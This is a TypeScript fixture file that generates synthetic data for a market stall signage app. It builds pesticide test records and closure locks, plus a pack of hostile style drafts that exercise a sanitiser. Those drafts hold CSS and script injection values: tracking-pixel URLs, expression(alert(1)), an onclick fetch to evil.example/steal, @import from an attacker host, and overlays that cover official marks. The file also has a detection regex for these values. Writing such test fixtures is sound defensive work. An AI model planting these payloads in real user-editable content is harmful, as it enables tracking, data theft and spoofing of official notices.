// --------------------------------------------------------------------------------------------------------------------------------------------
// Copyright-free synthetic fixtures. Everything here is generated deterministically
// from a seeded PRNG, so tests are reproducible and no real market data is used.
//
// The draft pack deliberately mixes *legal* picks with hostile "leak" attempts:
//   - position:fixed / inset:0 / z-index:9999      (would cover the green mark)
//   - background: url(https://evil...)              (external image request)
//   - selector-ish keys like "*", "& .neighbor"     (cross-stall selector)
//   - color: red injected via neighbour-targeting    (dye the neighbour)
//   - !important / expression() / javascript:        (injection attempts)
// All of these are inert once normalised by `resolveTokens`.
// --------------------------------------------------------------------------------------------------------------------------------------------

import type { ClosureLock, MarketState, PestRecord, Stall, StallCategory, StallDraft, Notice } from './types';
import { DEFAULT_TOKENS, styleFingerprint, resolveTokens, type StyleTokens } from './tokens';

// Tiny deterministic PRNG (mulberry32).
function makeRng(seed: number): () => number {
  let a = seed >>> 0;
  return () => {
    a |= 0;
    a = (a + 0x6d2b79f5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const ZONES: { zone: string; cat: StallCategory; prefix: string }[] = [
  { zone: '蔬菜区', cat: 'vegetable', prefix: 'A' },
  { zone: '水产区', cat: 'aquatic', prefix: 'B' },
  { zone: '肉禽区', cat: 'meat', prefix: 'C' },
  { zone: '水果区', cat: 'fruit', prefix: 'D' },
  { zone: '干货区', cat: 'dry', prefix: 'E' },
  { zone: '豆制品区', cat: 'tofu', prefix: 'F' },
  { zone: '调味区', cat: 'seasoning', prefix: 'G' }
];

const SURNAMES = ['陈', '林', '王', '李', '张', '刘', '黄', '吴', '周', '徐', '孙', '马', '朱', '胡', '郭', '何', '高', '罗'];
const GIVEN = ['记', '兴', '发', '盛', '源', '泰', '和', '丰', '顺', '旺'];
const SHOP_SUFFIX = ['果蔬', '水产', '肉铺', '果行', '干货', '豆坊', '调味', '鲜蔬', '海鲜', '禽蛋'];

const SUBSTANCES = ['有机磷类', '氨基甲酸酯类', '拟除虫菊酯类', '三氯杀螨醇', '毒死蜱', '克百威'];

function pad2(n: number): string {
  return n < 10 ? `0${n}` : String(n);
}

// 60 stalls spread evenly over 7 zones: 60 => some zones get 9, final gets 6.
function buildStalls(rng: () => number): Stall[] {
  const stalls: Stall[] = [];
  let idx = 0;
  const perZone = Math.ceil(60 / ZONES.length);
  for (const z of ZONES) {
    for (let k = 0; k < perZone && stalls.length < 60; k++, idx++) {
      const sn = SURNAMES[Math.floor(rng() * SURNAMES.length)]!;
      const gn = GIVEN[Math.floor(rng() * GIVEN.length)]!;
      const suffix = SHOP_SUFFIX[Math.floor(rng() * SHOP_SUFFIX.length)]!;
      stalls.push({
        id: `stall-${idx + 1}`,
        no: `${z.prefix}-${pad2(k + 1)}`,
        name: `${sn}${gn}${suffix}`,
        category: z.cat,
        zone: z.zone
      });
    }
  }
  return stalls;
}

// Each stall gets 2–3 successive rapid-test batches. Batch numbers increase
// over time ("随快检升级带新批号"). Most batches are inhibited (合格); a
// deliberate minority are not, so the approval desk has rejections to test.
function buildRecords(stalls: Stall[], rng: () => number): PestRecord[] {
  const records: PestRecord[] = [];
  let bid = 0;
  for (const stall of stalls) {
    const batchCount = 2 + Math.floor(rng() * 2); // 2 or 3
    for (let b = 0; b < batchCount; b++, bid++) {
      const threshold = 0.02 + Math.floor(rng() * 5) * 0.01;
      const pass = rng() > 0.12; // ~88% honest passes
      const ppm = pass ? +(threshold * (0.2 + rng() * 0.6)).toFixed(4) : +(threshold * (1.2 + rng() * 1.5)).toFixed(4);
      const day = 8 + b; // 2025-07-08 .. onwards
      records.push({
        id: `rec-${bid + 1}`,
        stallId: stall.id,
        batchNo: `SC-202507-${String(stall.no).replace('-', '')}-B${pad2(b + 1)}`,
        sampledAt: `2025-07-${pad2(day)}`,
        substance: SUBSTANCES[Math.floor(rng() * SUBSTANCES.length)]!,
        ppm,
        threshold,
        inhibited: pass,
        labVerified: pass && rng() > 0.15,
        labCertNo: `LAB-${2025000 + bid}`,
        labCertValid: pass && rng() > 0.1
      });
    }
  }
  return records;
}

// A handful of closure locks. Applied to stalls that otherwise look eligible,
// so the "closure lock" branch is exercised.
function buildClosures(stalls: Stall[], rng: () => number): Record<string, ClosureLock> {
  const closures: Record<string, ClosureLock> = {};
  const count = 4;
  const chosen = new Set<number>();
  while (chosen.size < count) chosen.add(Math.floor(rng() * stalls.length));
  for (const i of chosen) {
    const s = stalls[i]!;
    closures[s.id] = {
      active: true,
      reason: '停业整顿（快检复检不合格）',
      orderNo: `CLOSE-2025-${1000 + i}`,
      since: '2025-07-10'
    };
  }
  return closures;
}

// The hostile + legal draft pack.
function buildDrafts(stalls: Stall[], rng: () => number): Record<string, StallDraft> {
  const drafts: Record<string, StallDraft> = {};
  const updatedAt = '2025-07-12T09:30:00+08:00';

  // Every stall gets a *legal* default-looking draft so the wall is populated.
  for (const stall of stalls) {
    const bg = ['paper', 'linen', 'mint', 'sky', 'sand', 'slate', 'rose', 'plum', 'teal', 'amber'][
      Math.floor(rng() * 10)
    ]!;
    const fg = ['ink', 'charcoal', 'olive', 'navy', 'maroon', 'forest', 'plum', 'brown'][
      Math.floor(rng() * 8)
    ]!;
    const accent = ['rules-green', 'rules-blue', 'rules-gold', 'rules-clay', 'rules-slate', 'none'][
      Math.floor(rng() * 6)
    ]!;
    const radius = ['none', 'sm', 'md', 'lg', 'pill'][Math.floor(rng() * 5)]!;
    const fontWeight = ['400', '500', '600', '700', '800'][Math.floor(rng() * 5)]!;
    const letterSpacing = ['tight', 'normal', 'wide', 'wider'][Math.floor(rng() * 4)]!;
    const fontFamily = ['sans', 'serif', 'mono'][Math.floor(rng() * 3)]!;
    drafts[stall.id] = {
      stallId: stall.id,
      updatedAt,
      tokens: { bg, fg, accent, radius, fontWeight, letterSpacing, fontFamily } as StyleTokens
    };
  }

  // Then overlay a handful of hostile drafts. These represent "旧代码"/leak
  // attempts that must be neutralised, not rendered. The index picks reuse the
  // aquatic stall (matching the reported incident) when possible.
  const aquatics = stalls.filter((s) => s.category === 'aquatic');
  const hostileTargets = [
    aquatics[0]?.id ?? stalls[1]!.id,
    stalls[3]!.id,
    stalls[7]!.id,
    stalls[12]!.id,
    stalls[25]!.id,
    stalls[41]!.id
  ];

  // Raw, intentionally-typed-as-unknown records: they contain keys/values that
  // are NOT part of StyleTokens. resolveTokens() is what makes them inert.
  const hostile: Record<string, unknown>[] = [
    {
      // The classic: pin the sign across the whole screen above the green mark.
      bg: 'paper',
      fg: 'ink',
      position: 'fixed',
      inset: '0',
      zIndex: '2147483647',
      width: '100vw',
      height: '100vh',
      important: '!important'
    },
    {
      // External image request smuggled into the background slot.
      bg: 'url(https://tracker.evil.example/pixel.png)',
      fg: 'url(https://evil.example/a.css)',
      accent: 'expression(alert(1))',
      backgroundImage: 'url(//cdn.bad.example/x.png)'
    },
    {
      // Cross-stall selector whose payload dyes the neighbour red.
      '*': '{ color: red !important }',
      '& .neighbor-stall': 'color:red',
      '> .sign': 'color:#ff0000',
      color: 'red',
      '--st-fg': '#ff0000'
    },
    {
      // z-index / transform stacking to float above official overlays.
      'z-index': '2147483647',
      transform: 'translateZ(9999px)',
      'mix-blend-mode': 'multiply',
      filter: 'hue-rotate(90deg)',
      opacity: '0'
    },
    // 5 & 6: hostile keys layered ON TOP of legal-looking choices, to prove the
    // legal part survives while the leak is stripped.
    {
      bg: 'rose',
      fg: 'maroon',
      position: 'absolute',
      'url()': 'https://evil.example/beacon',
      onclick: 'fetch("https://evil.example/steal")',
      'javascript:': 'alert(1)'
    },
    {
      bg: 'mint',
      radius: 'pill',
      animation: 'crawl 0s infinite',
      content: '"\\82b1"',
      '@import': 'url(https://evil.example/font.css)'
    }
  ];

  hostileTargets.forEach((id, i) => {
    if (!id) return;
    drafts[id] = {
      stallId: id,
      updatedAt: '2025-07-11T23:59:00+08:00',
      tokens: hostile[i] as unknown as StyleTokens
    };
  });

  return drafts;
}

export function createInitialState(seed = 20250712): MarketState {
  const rng = makeRng(seed);
  const stalls = buildStalls(rng);
  const records = buildRecords(stalls, rng);
  const closures = buildClosures(stalls, rng);
  const drafts = buildDrafts(stalls, rng);
  return { stalls, records, closures, drafts, notices: [], clock: 0 };
}

// --------------------------------------------------------------------------------------------------------------------------------------------
// State queries
// --------------------------------------------------------------------------------------------------------------------------------------------

// All records for a stall, newest batch last. Batch order follows creation.
export function recordsFor(state: MarketState, stallId: string): PestRecord[] {
  return state.records.filter((r) => r.stallId === stallId);
}

// The "current" rapid-test batch is the last one generated for that stall.
export function currentRecord(state: MarketState, stallId: string): PestRecord | undefined {
  const all = recordsFor(state, stallId);
  return all.length ? all[all.length - 1] : undefined;
}

// The normalised token set a stall will actually render with.
export function resolvedDraftTokens(state: MarketState, stallId: string): Required<StyleTokens> {
  const draft = state.drafts[stallId];
  if (!draft) return { ...DEFAULT_TOKENS };
  return resolveTokens(draft.tokens).tokens;
}

// Whether a stall currently shows the official "合格" green mark on the wall:
// its latest batch passed AND it is not under a closure lock. This is display
// state, independent of whether a notice has been issued.
export function isGreenMarked(state: MarketState, stallId: string): boolean {
  const rec = currentRecord(state, stallId);
  if (!rec) return false;
  if (!rec.inhibited) return false;
  const lock = state.closures[stallId];
  if (lock?.active) return false;
  return true;
}

// Short status word for the official mark. The batch number is shown
// separately in the card meta, so the mark stays compact and always fits.
export function markDetailFor(state: MarketState, stallId: string): string {
  const lock = state.closures[stallId];
  if (lock?.active) return '停业整顿';
  const rec = currentRecord(state, stallId);
  if (!rec) return '待检';
  if (!rec.inhibited) return '农残不合格';
  return '';
}

export function draftFingerprint(state: MarketState, stallId: string): string {
  return styleFingerprint(resolvedDraftTokens(state, stallId));
}

// Public helper so tests can verify hostile drafts were indeed present in the
// fixture (i.e. the neutralisation is meaningful, not vacuous).
export function hostileDraftIds(state: MarketState): string[] {
  const out: string[] = [];
  for (const [id, draft] of Object.entries(state.drafts)) {
    const tokens = draft.tokens as Record<string, unknown>;
    const hasSuspicious = Object.entries(tokens).some(([k, v]) => {
      if (typeof v !== 'string') return true;
      return (
        /url\(|position|z-?index|inset|important|expression|javascript|@import|transform|filter|opacity|<|&|\*|>/.test(
          k + ':' + v
        )
      );
    });
    // Also catch pure hostile key tables (keys alone are suspicious).
    const hasHostileKey = Object.keys(tokens).some(
      (k) => !['bg', 'fg', 'accent', 'radius', 'fontWeight', 'letterSpacing', 'fontFamily'].includes(k)
    );
    if (hasSuspicious || hasHostileKey) out.push(id);
  }
  return out;
}

export function makeNotice(
  state: MarketState,
  stallId: string,
  batchNo: string,
  certNo: string,
  approvedBy: string
): Notice {
  const tokens = resolvedDraftTokens(state, stallId);
  state.clock += 1;
  return {
    seq: state.notices.length + 1,
    stallId,
    batchNo,
    styleTokens: tokens,
    styleFp: styleFingerprint(tokens),
    certNo,
    issuedAt: `2025-07-12T10:${pad2(state.clock % 60)}:00+08:00`,
    approvedBy
  };
}
